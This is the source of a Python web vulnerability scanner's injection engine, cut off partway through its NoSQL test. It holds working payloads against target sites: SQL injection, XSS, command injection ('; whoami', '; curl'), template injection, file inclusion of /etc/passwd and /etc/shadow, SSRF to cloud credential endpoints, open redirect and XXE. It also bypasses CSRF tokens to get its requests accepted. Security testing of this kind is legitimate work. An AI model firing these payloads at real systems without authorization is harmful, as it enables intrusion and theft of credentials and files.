import requests, re, time, json, random, string
from urllib.parse import urljoin, quote, urlparse
from concurrent.futures import ThreadPoolExecutor, as_completed, TimeoutError
from typing import Optional
from scanner.infrastructure import build_hardened_session, capture_evidence
from scanner.injection_resilience import (
    INJECTION_REQUEST_TIMEOUT,
    InjectionCircuitBreaker,
    ResilientInjectionSession,
    run_injection_test_suite,
)
from bs4 import BeautifulSoup

def _verify_xss_context(payload: str, html: str) -> dict | None:
    """Parse *html* with BeautifulSoup and decide whether *payload* is reflected
    in an executable DOM context.

    Returns a dict with ``context`` (str) and ``confidence`` ('high'/'medium')
    if the payload is in an exploitable position, or ``None`` to skip.
    """
    if payload not in html:
        return None

    # Fast reject: HTML-encoded payload (browser won't execute)
    escaped = payload.replace('<', '&lt;').replace('>', '&gt;')
    if escaped in html and payload not in html.replace(escaped, ''):
        return None

    try:
        from bs4 import BeautifulSoup, Comment
        soup = BeautifulSoup(html, 'html.parser')
    except Exception:
        # BeautifulSoup parse failure — fall back to basic string check
        if payload in html:
            return {'context': 'unknown (parse error)', 'confidence': 'medium'}
        return None

    # 1. Payload inside a <script> block as text
    for script in soup.find_all('script'):
        if script.text and payload in script.text:
            return {'context': 'script block', 'confidence': 'high'}

    # 2. Payload in an event-handler or URI attribute
    event_attrs = {
        'onclick', 'onerror', 'onload', 'onmouseover', 'onfocus', 'onblur',
        'onchange', 'onsubmit', 'oninput', 'onkeydown', 'onkeyup',
        'onmouseenter', 'onmouseleave', 'ontoggle', 'onstart',
    }
    for tag in soup.find_all(True):
        for attr, val in (tag.attrs or {}).items():
            if attr.lower() in event_attrs and isinstance(val, str) and payload in val:
                return {'context': f'event handler ({attr})', 'confidence': 'high'}
        for attr in ('href', 'src', 'action', 'formaction', 'data'):
            val = tag.attrs.get(attr, '') if tag.attrs else ''
            if isinstance(val, str) and 'javascript:' in val.lower() and payload in val:
                return {'context': f'{attr} (javascript: URI)', 'confidence': 'high'}

    # 3. Payload parsed as active HTML elements
    # If the payload contains HTML tags, and it was successfully injected,
    # BS4 will parse it into elements, so the raw payload string WON'T exist in any single text node.
    # If it DOES exist entirely in a text node, it means it was neutralized (e.g. inside <textarea> or comment).
    if '<' in payload and '>' in payload:
        in_safe_context = False
        for text_node in soup.find_all(string=True):
            if payload in text_node:
                parent = text_node.parent
                if isinstance(text_node, Comment):
                    in_safe_context = True
                elif parent and parent.name in ['textarea', 'title', 'noscript', 'xmp', 'style', 'iframe']:
                    in_safe_context = True
                else:
                    # It's in a normal text node but not parsed as HTML. Browser implicitly encoded it or it's inert.
                    in_safe_context = True
        
        if not in_safe_context:
            return {'context': 'parsed as HTML element', 'confidence': 'high'}

    # 4. Payload reflected unencoded in visible tag text (for payloads without tags)
    if '<' not in payload:
        for text_node in soup.find_all(string=True):
            if payload in text_node:
                parent = text_node.parent
                if not isinstance(text_node, Comment) and parent and parent.name not in ['textarea', 'title', 'noscript', 'xmp', 'style', 'script']:
                    return {'context': 'tag text body', 'confidence': 'medium'}

    return None


class InjectionEngine:
    def __init__(self, target_url: str, timeout: int = 15):
        self.target_url = target_url
        # Hard-capped (connect=2s, read=3s) — legacy `timeout` int is ignored for safety.
        self.connect_timeout = INJECTION_REQUEST_TIMEOUT[0]
        self.read_timeout = INJECTION_REQUEST_TIMEOUT[1]
        self.timeout = INJECTION_REQUEST_TIMEOUT
        self._breaker = InjectionCircuitBreaker()
        self.session = ResilientInjectionSession(self._breaker, max_retries=1)
        _header_probe = build_hardened_session(max_retries=0)
        try:
            self.session.headers.update(_header_probe.headers)
        finally:
            _header_probe.close()
        self.custom_payloads = []

    def _build_url(self, base_url, param, payload):
        base = base_url.split('?')[0] if '?' in base_url else base_url
        return f"{base}?{param}={quote(payload)}"

    def _test_via_post(self, url, param, payload, data_key='data'):
        """POST *payload* into *param* at *url*.

        Fetches the page first to extract any CSRF/anti-forgery token and
        includes it in the POST body so the server doesn't reject the request
        before it can evaluate the payload.
        """
        try:
            base = url.split('?')[0] if '?' in url else url
            field_name, token = self._fetch_csrf_token(base)
            post_data = {param: payload}
            if field_name and token:
                post_data[field_name] = token
            resp = self.session.post(base, data=post_data, timeout=self.timeout, verify=False)
            return resp
        except Exception:
            return None

    def _check_post_params(self, url) -> list:
        candidates = []
        if '?' in url:
            qs = url.split('?', 1)[1]
            for pair in qs.split('&'):
                if '=' in pair:
                    candidates.append(pair.split('=', 1)[0])
        candidates.extend(['id', 'q', 's', 'search', 'page', 'file', 'url', 'name', 'user', 'cmd', 'host', 'template', 'view', 'data', 'json', 'xml'])
        return list(set(candidates))[:8]

    # CSRF token extraction patterns — same set as form_authenticator.py
    _CSRF_PATTERNS = [
        re.compile(r'<input[^>]*name=["\']'  r'(csrf_token|_token|csrfmiddlewaretoken|authenticity_token|__RequestVerificationToken)'  r'["\'][^>]*value=["\']([^"\']+)["\']', re.I),
        re.compile(r'<meta[^>]*name=["\']csrf-token["\'][^>]*content=["\']([^"\']+)["\']', re.I),
        re.compile(r'<input[^>]*name=["\']csrf["\'][^>]*value=["\']([^"\']+)["\']', re.I),
    ]

    def _fetch_csrf_token(self, url: str) -> tuple:
        """GET *url* and return (field_name, token_value) or (None, None)."""
        try:
            r = self.session.get(url, timeout=self.timeout, verify=False)
            
            # 1. Extract from HTTP response headers
            header_keys = ['X-CSRF-Token', 'X-XSRF-Token', 'X-CSRFToken', 'CSRF-Token']
            for hk in header_keys:
                for r_hk, r_hv in r.headers.items():
                    if r_hk.lower() == hk.lower() and r_hv:
                        self.session.headers[r_hk] = r_hv
                        return hk, r_hv

            # 2. Extract from Set-Cookie patterns
            cookie_keys = ['csrf_token', 'xsrf-token', 'csrftoken', 'xsrf_token', '_csrf']
            try:
                set_cookie_headers = r.raw.headers.getlist('Set-Cookie')
            except AttributeError:
                set_cookie_headers = []

            for cookie_header in set_cookie_headers:
                for part in cookie_header.split(';'):
                    if '=' in part:
                        c_name, c_val = part.split('=', 1)
                        if any(ck in c_name.lower() for ck in cookie_keys) and c_val:
                            clean_val = c_val.strip()
                            if clean_val and not clean_val.lower().startswith('deleted'):
                                if 'xsrf' in c_name.lower():
                                    self.session.headers['X-XSRF-Token'] = clean_val
                                return c_name.strip(), clean_val

            # 3. Extract from request cookies
            for ck in cookie_keys:
                for c_name, c_val in r.cookies.items():
                    if ck in c_name.lower() and c_val:
                        if 'xsrf' in c_name.lower():
                            self.session.headers['X-XSRF-Token'] = c_val
                        return c_name, c_val

            # 4. Extract from HTML body
            html = r.text
            for pat in self._CSRF_PATTERNS:
                m = pat.search(html)
                if m:
                    groups = m.groups()
                    if len(groups) == 2:
                        return groups[0], groups[1]
                    return 'csrf_token', groups[0]
        except Exception:
            pass
        return None, None

    def test_sql_injection(self, url: str, params: list) -> list:
        findings = []

        time_payloads = [
            ("' OR SLEEP(5)-- -", 5),
            ("1' WAITFOR DELAY '0:0:5'--", 5),
            ("' OR pg_sleep(5)--", 5),
        ]

        error_payloads = [
            "'", "\"", "1'", "1\"", "\\'", "\\\"",
            "' OR 1=1-- -", "\" OR 1=1-- -",
            "' UNION SELECT 1,2,3-- -", "\" UNION SELECT 1,2,3-- -",
            "' AND 1=1-- -", "' AND 1=2-- -",
            "1' ORDER BY 1-- -", "1' ORDER BY 100-- -",
            "1' GROUP BY 1,2,3,4,5,6,7,8,9,10-- -",
            "1' HAVING 1=1-- -",
            "1 AND 1=1", "1 AND 1=2",
            "1' AND '1'='1", "1' AND '1'='2",
        ]

        union_payloads = [
            "' UNION SELECT NULL-- -",
            "' UNION SELECT NULL,NULL-- -",
            "' UNION SELECT NULL,NULL,NULL-- -",
            "' UNION SELECT NULL,NULL,NULL,NULL-- -",
            "' UNION SELECT NULL,NULL,NULL,NULL,NULL-- -",
            "' UNION SELECT 1,@@version,3-- -",
            "' UNION SELECT 1,version(),3-- -",
            "' UNION SELECT 1,user(),3-- -",
            "' UNION SELECT 1,database(),3-- -",
            "\" UNION SELECT 1,@@version,3-- -",
            "' UNION SELECT 1,table_name,3 FROM information_schema.tables-- -",
            "' UNION SELECT 1,column_name,3 FROM information_schema.columns WHERE table_name='users'-- -",
        ]

        blind_queries = [
            ("1' AND '1'='1", "1' AND '1'='2"),
            ("1 AND 1=1", "1 AND 1=2"),
            ("' AND '1'='1", "' AND '1'='2"),
            ("1' AND 1=1-- -", "1' AND 1=2-- -"),
        ]

        error_patterns = [
            (r'(?i)sql.*error|mysql.*error', 'MySQL'),
            (r'(?i)ora-[0-9]{4,}|oracle.*error', 'Oracle'),
            (r'(?i)postgresql.*error|psql.*error', 'PostgreSQL'),
            (r'(?i)microsoft.*ole db.*error|driver.*sql.*error', 'MSSQL'),
            (r'(?i)sqlite.*error|sqlite3.*error', 'SQLite'),
            (r'(?i)unclosed quotation mark|incorrect syntax near', 'MSSQL'),
            (r'(?i)warning: mysql|you have an error in your sql', 'MySQL'),
            (r'(?i)division by zero|unexpected end of sql', 'Generic'),
            (r'(?i)pg_.*error|psycopg.*error', 'PostgreSQL'),
            (r'(?i)mysql_fetch|mysql_num_rows|mysql_query', 'MySQL'),
        ]

        def test_param(param, base_url):
            param_findings = []

            base = base_url.split('?')[0] if '?' in base_url else base_url

            for payload in error_payloads:
                try:
                    test_url = f"{base}?{param}={quote(payload)}"
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    text = resp.text

                    for pattern, db in error_patterns:
                        if re.search(pattern, text):
                            param_findings.append({
                                'type': 'Error-Based SQL Injection',
                                'param': param,
                                'payload': payload,
                                'evidence': f'Database: {db}',
                                'url': test_url,
                                'confidence': 'high',
                            })
                            break

                    if payload == "'" and "'" in text and param_findings:
                        break
                except:
                    continue

            if not param_findings:
                # Time-based SQLi: measure baseline first, require 2/3 confirmations
                for payload, delay in time_payloads:
                    try:
                        # Baseline: measure normal response time
                        baseline_start = time.time()
                        self.session.get(f"{base}?{param}=1", timeout=self.timeout, verify=False)
                        baseline_time = time.time() - baseline_start

                        test_url = f"{base}?{param}={quote(payload)}"
                        confirmed_delays = 0
                        for _attempt in range(3):
                            start = time.time()
                            self.session.get(test_url, timeout=self.timeout, verify=False)
                            elapsed = time.time() - start
                            if elapsed >= delay * 0.8 and elapsed > baseline_time * 3:
                                confirmed_delays += 1

                        if confirmed_delays >= 2:
                            param_findings.append({
                                'type': 'Time-Based Blind SQL Injection',
                                'param': param,
                                'payload': payload,
                                'evidence': f'Confirmed {confirmed_delays}/3 attempts delayed (baseline: {baseline_time:.1f}s)',
                                'url': test_url,
                                'confidence': 'high' if confirmed_delays == 3 else 'medium',
                            })
                            break
                    except:
                        continue

            if not param_findings:
                # Boolean-based SQLi: compare true/false against a BASELINE
                # Profile baseline variance over 3 initial benign requests
                baseline_url = f"{base}?{param}=1"
                
                def _normalize(text):
                    text = re.sub(r'csrf[_-]?token["\s:=]+["\'][^"\']+["\']', '', text, flags=re.IGNORECASE)
                    text = re.sub(r'\d{10,}', '', text)  # timestamps
                    text = re.sub(r'nonce=["\'][^"\']+["\']', '', text, flags=re.IGNORECASE)
                    return text.strip()

                baseline_lengths = []
                last_r_b_text = ""
                for _ in range(3):
                    try:
                        r_b = self.session.get(baseline_url, timeout=self.timeout, verify=False)
                        last_r_b_text = r_b.text
                        baseline_lengths.append(len(_normalize(last_r_b_text)))
                    except:
                        pass
                
                if baseline_lengths:
                    avg_len = sum(baseline_lengths) / len(baseline_lengths)
                    variance = max(baseline_lengths) - min(baseline_lengths)
                    true_threshold = max(15, variance * 1.5, avg_len * 0.02)
                    false_threshold = max(50, variance * 3.0, avg_len * 0.05)
                else:
                    true_threshold = 50.0
                    false_threshold = 100.0

                norm_base = _normalize(last_r_b_text) if last_r_b_text else ""

                for true_payload, false_payload in blind_queries:
                    try:
                        true_url = f"{base}?{param}={quote(true_payload)}"
                        false_url = f"{base}?{param}={quote(false_payload)}"
                        r_true = self.session.get(true_url, timeout=self.timeout, verify=False)
                        r_false = self.session.get(false_url, timeout=self.timeout, verify=False)

                        norm_true = _normalize(r_true.text)
                        norm_false = _normalize(r_false.text)

                        # Only flag if true matches baseline AND false diverges significantly from baseline
                        true_matches_baseline = abs(len(norm_true) - len(norm_base)) < true_threshold
                        false_diverges = abs(len(norm_base) - len(norm_false)) > false_threshold

                        if true_matches_baseline and false_diverges:
                            param_findings.append({
                                'type': 'Boolean-Based Blind SQL Injection',
                                'param': param,
                                'payload': f'{true_payload} vs {false_payload}',
                                'evidence': f'Baseline-validated: true≈baseline, false differs by {abs(len(norm_base)-len(norm_false))}B (dynamic thresholds: true < {int(true_threshold)}B, false > {int(false_threshold)}B)',
                                'url': base,
                                'confidence': 'medium',
                            })
                            break
                    except:
                        continue

            if not param_findings:
                union_text_lengths = []
                for payload in union_payloads[:7]:
                    try:
                        test_url = f"{base}?{param}={quote(payload)}"
                        resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                        union_text_lengths.append(len(resp.text))
                    except:
                        continue
                if union_text_lengths and max(union_text_lengths) - min(union_text_lengths) > 200:
                    param_findings.append({
                        'type': 'Potential UNION-Based SQL Injection',
                        'param': param,
                        'payload': 'UNION SELECT NULL tests',
                        'evidence': f'Column count detection: varying response sizes',
                        'url': base,
                        'confidence': 'low',
                    })

            return param_findings

        for param in params:
            results = test_param(param, url)
            findings.extend(results)

        for param in self._check_post_params(url)[:3]:
            for payload in error_payloads[:4]:
                try:
                    resp = self._test_via_post(url, param, payload)
                    if resp:
                        text = resp.text
                        for pattern, db in error_patterns:
                            if re.search(pattern, text):
                                findings.append({
                                    'type': 'Error-Based SQL Injection (POST)',
                                    'param': param,
                                    'payload': payload,
                                    'evidence': f'Database: {db} via POST',
                                    'url': url,
                                    'confidence': 'high',
                                })
                                break
                except:
                    continue

        return findings

    def test_xss(self, url: str, params: list) -> list:
        findings = []

        xss_payloads = [
            {'payload': '<script>alert(1)</script>', 'type': 'Basic Script'},
            {'payload': '"><script>alert(1)</script>', 'type': 'Tag Breakout'},
            {'payload': '\'><script>alert(1)</script>', 'type': 'Single Quote Breakout'},
            {'payload': '<img src=x onerror=alert(1)>', 'type': 'Image OnError'},
            {'payload': '<svg/onload=alert(1)>', 'type': 'SVG OnLoad'},
            {'payload': '<body onload=alert(1)>', 'type': 'Body OnLoad'},
            {'payload': '<input autofocus onfocus=alert(1)>', 'type': 'Input OnFocus'},
            {'payload': '"><img src=x onerror=alert(1)>', 'type': 'Tag Breakout + Image'},
            {'payload': "'-alert(1)-'", 'type': 'Context Breakout'},
            {'payload': '`-alert(1)-`', 'type': 'Template Literal'},
            {'payload': '<script>eval(atob(\'YWxlcnQoMSk=\'))</script>', 'type': 'Base64 Evasion'},
            {'payload': '<a onmouseover=alert(1)>test</a>', 'type': 'Hover-based XSS'},
            {'payload': '<details/open/ontoggle=alert(1)>', 'type': 'Details OnToggle'},
            {'payload': '<marquee/onstart=alert(1)>', 'type': 'Marquee OnStart'},
            {'payload': 'javascript:alert(1)//', 'type': 'Pseudo-Protocol'},
            {'payload': '" autofocus onfocus="alert(1)', 'type': 'Attribute Injection'},
        ]

        dom_payloads = [
            '#<script>alert(1)</script>',
            '#"><script>alert(1)</script>',
            'javascript:alert(1)//',
            '# onload="alert(1)"',
        ]

        def test_param(param, base_url):
            param_findings = []
            base = base_url.split('?')[0] if '?' in base_url else base_url

            for xss in xss_payloads:
                try:
                    test_url = f"{base}?{param}={quote(xss['payload'])}"
                    result = capture_evidence(self.session, 'GET', test_url, timeout=self.timeout)
                    resp = result['http']['response_obj']
                    if not resp or resp.status_code != 200:
                        continue

                    ctx = _verify_xss_context(xss['payload'], resp.text)
                    if ctx is None:
                        continue

                    # Non-HTML content types cannot execute scripts
                    content_type = resp.headers.get('Content-Type', '').lower()
                    if any(ct in content_type for ct in ['application/json', 'application/xml', 'text/plain']):
                        continue

                    param_findings.append({
                        'type': f'Reflected XSS ({xss["type"]})',
                        'param': param,
                        'payload': xss['payload'],
                        'url': test_url,
                        'evidence': f'{result["evidence"]} | Context: {ctx["context"]}',
                        'http_evidence': result['http'],
                        'confidence': ctx['confidence'],
                    })
                    break
                except Exception:
                    continue

            if not param_findings:
                for payload in dom_payloads:
                    try:
                        test_url = f"{base}#{param}={quote(payload)}"
                        resp = self.session.get(base, timeout=self.timeout, verify=False)
                        if '<script>' in payload and resp.status_code == 200:
                            param_findings.append({
                                'type': 'Potential DOM-Based XSS',
                                'param': param,
                                'payload': payload,
                                'url': base,
                                'evidence': 'Hash-based injection (requires manual verification)',
                                'confidence': 'low',
                            })
                            break
                    except:
                        continue

            if not param_findings:
                try:
                    test_url = f"{base}?{param}={quote('<script>alert(1)</script>')}"
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    if resp.status_code == 200:
                        text = resp.text.lower()
                        if param.lower() in text:
                            param_findings.append({
                                'type': 'Potential XSS Vector',
                                'param': param,
                                'payload': 'Testing required (parameter reflected in response)',
                                'url': test_url,
                                'evidence': f'Parameter "{param}" appears in response body',
                                'confidence': 'low',
                            })
                except:
                    pass

            return param_findings

        for param in params:
            results = test_param(param, url)
            findings.extend(results)

        for param in self._check_post_params(url)[:3]:
            for xss in xss_payloads[:6]:
                try:
                    resp = self._test_via_post(url, param, xss['payload'])
                    if resp and xss['payload'] in resp.text:
                        # Check if payload is HTML-encoded (not exploitable)
                        escaped = xss['payload'].replace('<', '&lt;').replace('>', '&gt;')
                        if escaped in resp.text:
                            continue  # HTML-encoded, skip

                        # Check Content-Type — JSON/XML responses don't execute scripts
                        content_type = resp.headers.get('Content-Type', '').lower()
                        if any(ct in content_type for ct in ['application/json', 'application/xml', 'text/plain']):
                            continue  # Non-HTML context, skip

                        findings.append({
                            'type': f'Reflected XSS via POST ({xss["type"]})',
                            'param': param,
                            'payload': xss['payload'],
                            'url': url,
                            'evidence': f'POST parameter reflects unencoded payload in HTML context',
                            'confidence': 'high',
                        })
                        break
                except:
                    continue

        return findings

    def test_command_injection(self, url: str, params: list) -> list:
        findings = []

        cmd_payloads = [
            {'payload': '; whoami', 'check': ['root', 'admin', 'user', 'nt authority', 'desktop-']},
            {'payload': '| whoami', 'check': ['root', 'admin', 'user', 'nt authority']},
            {'payload': '`whoami`', 'check': ['root', 'admin', 'user']},
            {'payload': '$(whoami)', 'check': ['root', 'admin', 'user']},
            {'payload': '; id', 'check': ['uid=', 'gid=', 'groups=']},
            {'payload': '| id', 'check': ['uid=', 'gid=']},
            {'payload': '; ping -c 1 127.0.0.1', 'check': ['1 packets', '1 received', 'ttl='], 'delay': True},
            {'payload': '| ping -n 1 127.0.0.1', 'check': ['ttl=', 'bytes=', 'reply from'], 'delay': True},
            {'payload': '; echo INJECTED', 'check': ['INJECTED']},
            {'payload': '| echo INJECTED', 'check': ['INJECTED']},
            {'payload': '& echo INJECTED &', 'check': ['INJECTED']},
            {'payload': '|| echo INJECTED', 'check': ['INJECTED']},
            {'payload': '; nslookup google.com', 'check': ['address:', 'name:', 'google.com']},
            {'payload': '; curl http://test.com', 'check': ['curl', 'test.com'], 'delay': True},
        ]

        time_payloads = [
            ('; sleep 5', 5),
            ('| sleep 5', 5),
        ]

        def test_param(param, base_url):
            param_findings = []
            base = base_url.split('?')[0] if '?' in base_url else base_url

            for cmd in cmd_payloads:
                try:
                    test_url = f"{base}?{param}={quote(cmd['payload'])}"
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    text = resp.text.lower()

                    for check in cmd['check']:
                        if check.lower() in text:
                            param_findings.append({
                                'type': 'Command Injection (Output-Based)',
                                'param': param,
                                'payload': cmd['payload'],
                                'evidence': f'Output: "{check}" found in response',
                                'url': test_url,
                                'confidence': 'high',
                            })
                            break

                    if param_findings:
                        break
                except:
                    continue

            if not param_findings:
                for payload, delay in time_payloads:
                    try:
                        test_url = f"{base}?{param}={quote(payload)}"
                        start = time.time()
                        resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                        elapsed = time.time() - start
                        if elapsed >= delay * 0.8:
                            param_findings.append({
                                'type': 'Blind Command Injection (Time-Based)',
                                'param': param,
                                'payload': payload,
                                'evidence': f'Response time: {elapsed:.1f}s (expected >{delay}s)',
                                'url': test_url,
                                'confidence': 'medium',
                            })
                            break
                    except:
                        continue

            return param_findings

        for param in params:
            results = test_param(param, url)
            findings.extend(results)

        for param in self._check_post_params(url)[:3]:
            for cmd in cmd_payloads[:4]:
                try:
                    resp = self._test_via_post(url, param, cmd['payload'])
                    if resp:
                        text = resp.text.lower()
                        for check in cmd['check']:
                            if check.lower() in text:
                                findings.append({
                                    'type': 'Command Injection via POST (Output-Based)',
                                    'param': param,
                                    'payload': cmd['payload'],
                                    'evidence': f'Output via POST: "{check}" found in response',
                                    'url': url,
                                    'confidence': 'high',
                                })
                                break
                except:
                    continue

        return findings

    def test_ssti(self, url: str, params: list) -> list:
        findings = []

        ssti_payloads = [
            {'payload': '{{7*7}}', 'expected': '49', 'engine': 'Jinja2/Twig'},
            {'payload': '${7*7}', 'expected': '49', 'engine': 'Freemarker'},
            {'payload': '<%= 7*7 %>', 'expected': '49', 'engine': 'ERB'},
            {'payload': '#{7*7}', 'expected': '49', 'engine': 'Smarty'},
            {'payload': '${{7*7}}', 'expected': '49', 'engine': 'Velocity'},
            {'payload': '{{7*\'7\'}}', 'expected': '7777777', 'engine': 'Jinja2'},
            {'payload': '{{config}}', 'expected': 'config', 'engine': 'Jinja2'},
            {'payload': '${7*7}', 'expected': '14', 'engine': 'Mvel'},
        ]

        def test_param(param, base_url):
            param_findings = []
            base = base_url.split('?')[0] if '?' in base_url else base_url

            for ssti in ssti_payloads:
                try:
                    test_url = f"{base}?{param}={quote(ssti['payload'])}"
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    text = resp.text

                    if ssti['expected'] in text and ssti['payload'] not in text:
                        param_findings.append({
                            'type': f'SSTI ({ssti["engine"]})',
                            'param': param,
                            'payload': ssti['payload'],
                            'evidence': f'Math evaluation: {ssti["expected"]} in response',
                            'url': test_url,
                            'confidence': 'high',
                            'engine': ssti['engine'],
                        })
                        break

                    if ssti['expected'] in text:
                        param_findings.append({
                            'type': f'SSTI (Potential - {ssti["engine"]})',
                            'param': param,
                            'payload': ssti['payload'],
                            'evidence': f'String found in response (may be reflected)',
                            'url': test_url,
                            'confidence': 'low',
                            'engine': ssti['engine'],
                        })
                except:
                    continue

            return param_findings

        for param in params:
            results = test_param(param, url)
            findings.extend(results)

        for param in self._check_post_params(url)[:3]:
            for ssti in ssti_payloads[:4]:
                try:
                    resp = self._test_via_post(url, param, ssti['payload'])
                    if resp and ssti['expected'] in resp.text and ssti['payload'] not in resp.text:
                        findings.append({
                            'type': f'SSTI via POST ({ssti["engine"]})',
                            'param': param,
                            'payload': ssti['payload'],
                            'evidence': f'POST evaluation: {ssti["expected"]} in response',
                            'url': url,
                            'confidence': 'high',
                            'engine': ssti['engine'],
                        })
                        break
                except:
                    continue

        return findings

    def test_lfi(self, url: str, params: list) -> list:
        findings = []

        lfi_payloads = [
            {'payload': '../../../etc/passwd', 'check': 'root:', 'os': 'Linux'},
            {'payload': '....//....//....//etc/passwd', 'check': 'root:', 'os': 'Linux'},
            {'payload': '..\\..\\..\\windows\\win.ini', 'check': '[fonts]', 'os': 'Windows'},
            {'payload': '../../../../../../etc/passwd', 'check': 'root:', 'os': 'Linux'},
            {'payload': '..;/..;/..;/etc/passwd', 'check': 'root:', 'os': 'Linux'},
            {'payload': 'php://filter/convert.base64-encode/resource=index.php', 'check': 'PD9waHA', 'os': 'PHP'},
            {'payload': 'php://filter/convert.base64-encode/resource=../../../../etc/passwd', 'check': 'cm9vd', 'os': 'PHP'},
            {'payload': '/proc/self/environ', 'check': 'HOME=', 'os': 'Linux'},
            {'payload': '../../../etc/shadow', 'check': '$6$', 'os': 'Linux'},
            {'payload': '/.git/config', 'check': '[core]', 'os': 'Git'},
            {'payload': 'file:///etc/passwd', 'check': 'root:', 'os': 'Linux'},
            {'payload': '/WEB-INF/web.xml', 'check': 'web-app', 'os': 'Java'},
        ]

        def test_param(param, base_url):
            param_findings = []
            base = base_url.split('?')[0] if '?' in base_url else base_url

            for lfi in lfi_payloads:
                try:
                    test_url = f"{base}?{param}={quote(lfi['payload'])}"
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    text = resp.text

                    if lfi['check'].lower() in text.lower():
                        param_findings.append({
                            'type': f'Local File Inclusion ({lfi["os"]})',
                            'param': param,
                            'payload': lfi['payload'],
                            'evidence': f'{lfi["check"]} found in response',
                            'url': test_url,
                            'confidence': 'high',
                        })
                        break
                except:
                    continue

            return param_findings

        for param in params:
            results = test_param(param, url)
            findings.extend(results)

        for param in self._check_post_params(url)[:3]:
            for lfi in lfi_payloads[:4]:
                try:
                    resp = self._test_via_post(url, param, lfi['payload'])
                    if resp and lfi['check'].lower() in resp.text.lower():
                        findings.append({
                            'type': f'Local File Inclusion via POST ({lfi["os"]})',
                            'param': param,
                            'payload': lfi['payload'],
                            'evidence': f'POST LFI: {lfi["check"]} found in response',
                            'url': url,
                            'confidence': 'high',
                        })
                        break
                except:
                    continue

        return findings

    def test_ssrf(self, url: str, params: list) -> list:
        findings = []

        ssrf_payloads = [
            {'url': 'http://169.254.169.254/latest/meta-data/', 'service': 'AWS Metadata', 'check': ['ami-id', 'instance-id', 'iam/']},
            {'url': 'http://169.254.169.254/latest/meta-data/iam/security-credentials/', 'service': 'AWS Credentials', 'check': ['AccessKeyId', 'SecretAccessKey']},
            {'url': 'http://metadata.google.internal/computeMetadata/v1/', 'service': 'GCP Metadata', 'check': ['project', 'instance']},
            {'url': 'http://169.254.169.254/metadata/instance?api-version=2021-02-01', 'service': 'Azure Metadata', 'check': ['compute', 'network']},
            {'url': 'http://127.0.0.1:22/', 'service': 'Localhost Probe', 'check': ['SSH', 'ssh']},
            {'url': 'http://127.0.0.1:3306/', 'service': 'Local MySQL', 'check': ['mysql', 'MariaDB']},
            {'url': 'http://127.0.0.1:6379/', 'service': 'Local Redis', 'check': ['redis', '-REDIS']},
            {'url': 'file:///etc/passwd', 'service': 'Local File Read', 'check': ['root:']},
            {'url': 'http://[::1]:80/', 'service': 'IPv6 Localhost', 'check': ['http', 'html', '<!']},
            {'url': 'http://0.0.0.0:8080/', 'service': 'Zero-address Probe', 'check': ['http', 'html', '<!']},
            {'url': 'http://127.0.0.1:9200/', 'service': 'Local Elasticsearch', 'check': ['elasticsearch', 'cluster_name']},
            {'url': 'https://attacker.com/ssrf-test', 'service': 'External Callback', 'check': ['ssrf-test']},
        ]

        def test_param(param, base_url):
            param_findings = []
            base = base_url.split('?')[0] if '?' in base_url else base_url

            for ssrf in ssrf_payloads:
                try:
                    test_url = f"{base}?{param}={quote(ssrf['url'])}"
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    text = resp.text

                    for check in ssrf['check']:
                        if check.lower() in text.lower():
                            param_findings.append({
                                'type': f'SSRF ({ssrf["service"]})',
                                'param': param,
                                'payload': ssrf['url'],
                                'evidence': f'Response contains: {check}',
                                'url': test_url,
                                'confidence': 'high',
                            })
                            break

                    if param_findings:
                        break
                except:
                    continue

            return param_findings

        for param in params:
            results = test_param(param, url)
            findings.extend(results)

        for param in self._check_post_params(url)[:3]:
            for ssrf in ssrf_payloads[:4]:
                try:
                    resp = self._test_via_post(url, param, ssrf['url'])
                    if resp:
                        text = resp.text
                        for check in ssrf['check']:
                            if check.lower() in text.lower():
                                findings.append({
                                    'type': f'SSRF via POST ({ssrf["service"]})',
                                    'param': param,
                                    'payload': ssrf['url'],
                                    'evidence': f'POST SSRF: {check} in response',
                                    'url': url,
                                    'confidence': 'high',
                                })
                                break
                except:
                    continue

        return findings

    def test_open_redirect(self, url: str, params: list) -> list:
        findings = []

        redirect_payloads = [
            'https://evil.com',
            '//evil.com',
            '//evil.com/',
            'https://evil.com/redirect',
            'http://evil.com',
            '///evil.com',
            'https:evil.com',
            '/\\evil.com',
        ]

        def test_param(param, base_url):
            param_findings = []
            base = base_url.split('?')[0] if '?' in base_url else base_url

            for payload in redirect_payloads:
                try:
                    test_url = f"{base}?{param}={quote(payload)}"
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False, allow_redirects=False)
                    location = resp.headers.get('Location', '')
                    if 'evil.com' in location and resp.status_code in [301, 302, 303, 307, 308]:
                        param_findings.append({
                            'type': 'Open Redirect',
                            'param': param,
                            'payload': payload,
                            'evidence': f'Redirect to: {location}',
                            'url': test_url,
                            'confidence': 'high',
                        })
                        break
                except:
                    continue

            return param_findings

        for param in params:
            results = test_param(param, url)
            findings.extend(results)

        return findings

    def test_xxe(self, url: str, params: list) -> list:
        findings = []
        xxe_payloads = [
            '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>',
            '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/passwd">]><root>&xxe;</root>',
            '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % xxe SYSTEM "file:///etc/hosts">%xxe;]><root>test</root>',
            '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><root>&xxe;</root>',
        ]
        for param in params:
            base = url.split('?')[0] if '?' in url else url
            for payload in xxe_payloads[:3]:
                try:
                    r = self.session.post(base, data={param: payload}, timeout=self.timeout, verify=False)
                    if 'root:' in r.text or 'localhost' in r.text or 'ami-id' in r.text or 'PD9waHA' in r.text:
                        findings.append({'type':'XXE (External Entity)','param':param,'payload':payload,
                            'evidence':'File read / SSRF via XXE','url':base,'confidence':'high'})
                        break
                except: continue
        return findings

    def test_nosqli(self, url: str, params: list) -> list:
        findings = []
        payloads = [
            '{"$gt":""}', '{"$ne":""}', '{"$where":"1==1"}',
